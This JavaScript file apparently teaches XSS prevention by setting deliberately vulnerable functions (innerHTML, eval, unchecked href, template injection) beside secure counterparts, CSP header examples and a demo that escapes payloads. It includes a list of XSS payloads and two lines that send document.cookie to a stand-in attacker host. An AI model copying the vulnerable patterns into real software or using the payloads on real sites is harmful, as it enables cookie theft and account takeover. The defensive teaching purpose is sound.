/**
 * XSS (Cross-Site Scripting) Vulnerability Demo
 * =============================================
 * Demonstrating VULNERABLE vs SECURE patterns for XSS prevention.
 * 
 * ⚠️ WARNING: The vulnerable examples are for educational purposes only!
 * NEVER use these patterns in production code!
 */

// =============================================================================
// ❌ VULNERABLE Examples - DO NOT USE!
// =============================================================================

/**
 * ❌ VULNERABLE: Direct innerHTML injection
 * 
 * An attacker could input: <img src=x onerror="alert('XSS')">
 * Or: <script>document.location='https://attacker.invalid?cookie='+document.cookie</script>
 */
function vulnerableRenderComment(comment) {
    // ❌ NEVER do this with user input!
    const div = document.createElement('div');
    div.innerHTML = comment;
    return div;
}

/**
 * ❌ VULNERABLE: Using eval() with user input
 * 
 * This is extremely dangerous - attacker has full JavaScript execution!
 */
function vulnerableCalculate(expression) {
    // ❌ NEVER use eval with user input!
    return eval(expression);
}

/**
 * ❌ VULNERABLE: Setting href with user input
 * 
 * An attacker could input: javascript:alert('XSS')
 */
function vulnerableSetLink(url) {
    // ❌ Don't directly use user input in href
    const link = document.createElement('a');
    link.href = url;
    link.textContent = 'Click here';
    return link;
}

/**
 * ❌ VULNERABLE: Template literal injection
 * 
 * Still vulnerable even though it looks "modern"
 */
function vulnerableTemplate(username) {
    // ❌ This is still vulnerable!
    const html = `<div class="user-greeting">Hello, ${username}!</div>`;
    document.body.innerHTML += html;
}

// =============================================================================
// ✅ SECURE Examples - Use These Patterns!
// =============================================================================

/**
 * ✅ SECURE: Escape HTML entities
 */
function escapeHtml(text) {
    const escapeMap = {
        '&': '&amp;',
        '<': '&lt;',
        '>': '&gt;',
        '"': '&quot;',
        "'": '&#x27;',
        '/': '&#x2F;',
        '`': '&#x60;'
    };
    return String(text).replace(/[&<>"'`/]/g, char => escapeMap[char]);
}

/**
 * ✅ SECURE: Use textContent instead of innerHTML
 */
function secureRenderComment(comment) {
    const div = document.createElement('div');
    // ✅ textContent inserts a text node; it does not parse the value as HTML
    div.textContent = comment;
    return div;
}

/**
 * ✅ SECURE: Create elements safely using DOM APIs
 */
function secureRenderUserCard(user) {
    const card = document.createElement('div');
    card.className = 'user-card';

    const nameEl = document.createElement('h3');
    nameEl.textContent = user.name;  // ✅ Safe

    const emailEl = document.createElement('p');
    emailEl.textContent = user.email;  // ✅ Safe

    card.appendChild(nameEl);
    card.appendChild(emailEl);

    return card;
}

/**
 * ✅ SECURE: Validate URLs before using
 */
function secureSetLink(url) {
    const link = document.createElement('a');
    if (typeof url !== 'string' || url.length > 2048 || /[\u0000-\u0020\u007f\\]/u.test(url)) {
        link.href = '#';
        link.textContent = 'Invalid link';
        return link;
    }

    // ✅ Validate the URL protocol
    try {
        const parsed = new URL(url);
        const allowedProtocols = ['http:', 'https:'];

        if (!allowedProtocols.includes(parsed.protocol)) {
            console.warn('Invalid URL protocol rejected:', parsed.protocol);
            link.href = '#';
            link.textContent = 'Invalid link';
            return link;
        }

        if (parsed.username || parsed.password) throw new Error('Credential-bearing URL');
        link.href = parsed.href;
    } catch (e) {
        link.href = '#';
        link.textContent = 'Invalid link';
        return link;
    }

    link.textContent = 'Click here';
    // ✅ Add rel="noopener" for external links
    link.rel = 'noopener noreferrer';
    return link;
}

/**
 * Evaluate a small arithmetic grammar without executing JavaScript.
 * Supports decimal numbers, + - * /, unary signs and parentheses.
 * Invalid/oversized/deep expressions and non-finite results return NaN.
 * Floating-point arithmetic is for this lesson, not financial calculations.
 */
function secureCalculate(expression) {
    if (typeof expression !== 'string' || !expression || expression.length > 512) return NaN;
    const compact = expression.replace(/\s/gu, '');
    const tokens = expression.match(/[0-9]+(?:\.[0-9]+)?|\.[0-9]+|[()+*/-]/g) || [];
    if (!tokens.length || tokens.join('') !== compact) return NaN;
    let position = 0;

    function finite(value) {
        if (!Number.isFinite(value)) throw new RangeError('Non-finite result');
        return value;
    }
    function factor(depth) {
        if (depth > 32) throw new RangeError('Expression too deep');
        const token = tokens[position++];
        if (token === '+') return factor(depth + 1);
        if (token === '-') return -factor(depth + 1);
        if (token === '(') {
            const value = sum(depth + 1);
            if (tokens[position++] !== ')') throw new SyntaxError('Missing closing parenthesis');
            return value;
        }
        if (token === undefined || !/^(?:[0-9]+(?:\.[0-9]+)?|\.[0-9]+)$/.test(token)) {
            throw new SyntaxError('Expected a number');
        }
        return finite(Number(token));
    }
    function product(depth) {
        let value = factor(depth);
        while (tokens[position] === '*' || tokens[position] === '/') {
            const operator = tokens[position++];
            const rhs = factor(depth);
            value = finite(operator === '*' ? value * rhs : value / rhs);
        }
        return value;
    }
    function sum(depth) {
        let value = product(depth);
        while (tokens[position] === '+' || tokens[position] === '-') {
            const operator = tokens[position++];
            const rhs = product(depth);
            value = finite(operator === '+' ? value + rhs : value - rhs);
        }
        return value;
    }
    try {
        const result = finite(sum(0));
        return position === tokens.length ? result : NaN;
    } catch {
        return NaN;
    }
}

/**
 * ✅ SECURE: Template with escaped output
 */
function secureTemplate(username) {
    const container = document.createElement('div');
    container.className = 'user-greeting';
    container.textContent = `Hello, ${username}!`;  // ✅ Safe
    return container;
}

// =============================================================================
// Content Security Policy (CSP) Examples
// =============================================================================

/**
 * CSP Header Examples (set on server)
 * 
 * Basic CSP:
 * Content-Security-Policy: default-src 'self';
 * 
 * More restrictive:
 * Content-Security-Policy: 
 *   default-src 'self';
 *   script-src 'self';
 *   style-src 'self';
 *   img-src 'self' data:;
 *   font-src 'self';
 *   connect-src 'self' https://api.example.com;
 *   frame-ancestors 'none';
 *   object-src 'none';
 *   base-uri 'none';
 *   form-action 'self';
 *   
 * Report violations:
 * Content-Security-Policy-Report-Only: default-src 'self'; report-uri /csp-report
 */

/*
 * Deliver CSP as an HTTP response header before the page runs. A dynamically
 * inserted meta element cannot retroactively protect scripts already executed,
 * and meta policies do not support frame-ancestors or report-only mode.
 *
 * Rich HTML requires a maintained sanitizer configured for your allowed elements.
 * This dependency-free demo does not bundle DOMPurify or pretend HTML escaping
 * implements it. See docs/BEST_PRACTICES.md for the distinction.
 */

// =============================================================================
// Attack Demonstrations
// =============================================================================

const xssPayloads = [
    // Basic script injection
    '<script>alert("XSS")</script>',

    // Image onerror
    '<img src=x onerror="alert(\'XSS\')">',

    // SVG onload
    '<svg onload="alert(\'XSS\')">',

    // Event handler
    '<div onmouseover="alert(\'XSS\')">Hover me</div>',

    // javascript: URL
    'javascript:alert("XSS")',

    // Data URL
    '<a href="data:text/html,<script>alert(\'XSS\')</script>">Click</a>',

    // Encoded payload
    '<img src=x onerror="&#97;&#108;&#101;&#114;&#116;(\'XSS\')">',

    // Cookie theft
    '<script>document.location="https://attacker.invalid?c="+document.cookie</script>'
];

function demonstrateXSS() {
    console.log('='.repeat(70));
    console.log('XSS Attack Prevention Demo');
    console.log('='.repeat(70));

    console.log('\n🚨 Common XSS Payloads:');
    xssPayloads.forEach((payload, i) => {
        console.log(`  ${i + 1}. ${payload.substring(0, 60)}...`);
    });

    console.log('\n🛡️ Encoding payloads as HTML text:');
    xssPayloads.slice(0, 3).forEach(payload => {
        console.log(`  Original: ${payload}`);
        console.log(`  Escaped:  ${escapeHtml(payload)}`);
        console.log('');
    });

    console.log('\n✅ Key Takeaways:');
    console.log('  1. Use textContent instead of innerHTML');
    console.log('  2. Encode for the exact output context; prefer textContent');
    console.log('  3. Use a maintained sanitizer when rich HTML is required');
    console.log('  4. Implement Content Security Policy (CSP)');
    console.log('  5. Validate URLs before using in href/src');
    console.log('  6. Never use eval() with user input');
    console.log('='.repeat(70));
}

// Run demo if executed directly
if (typeof require !== 'undefined' && require.main === module) {
    demonstrateXSS();
}

// Export for use as module
if (typeof module !== 'undefined' && module.exports) {
    module.exports = {
        escapeHtml,
        secureRenderComment,
        secureRenderUserCard,
        secureSetLink,
        secureCalculate,
        secureTemplate,
        demonstrateXSS
    };
}
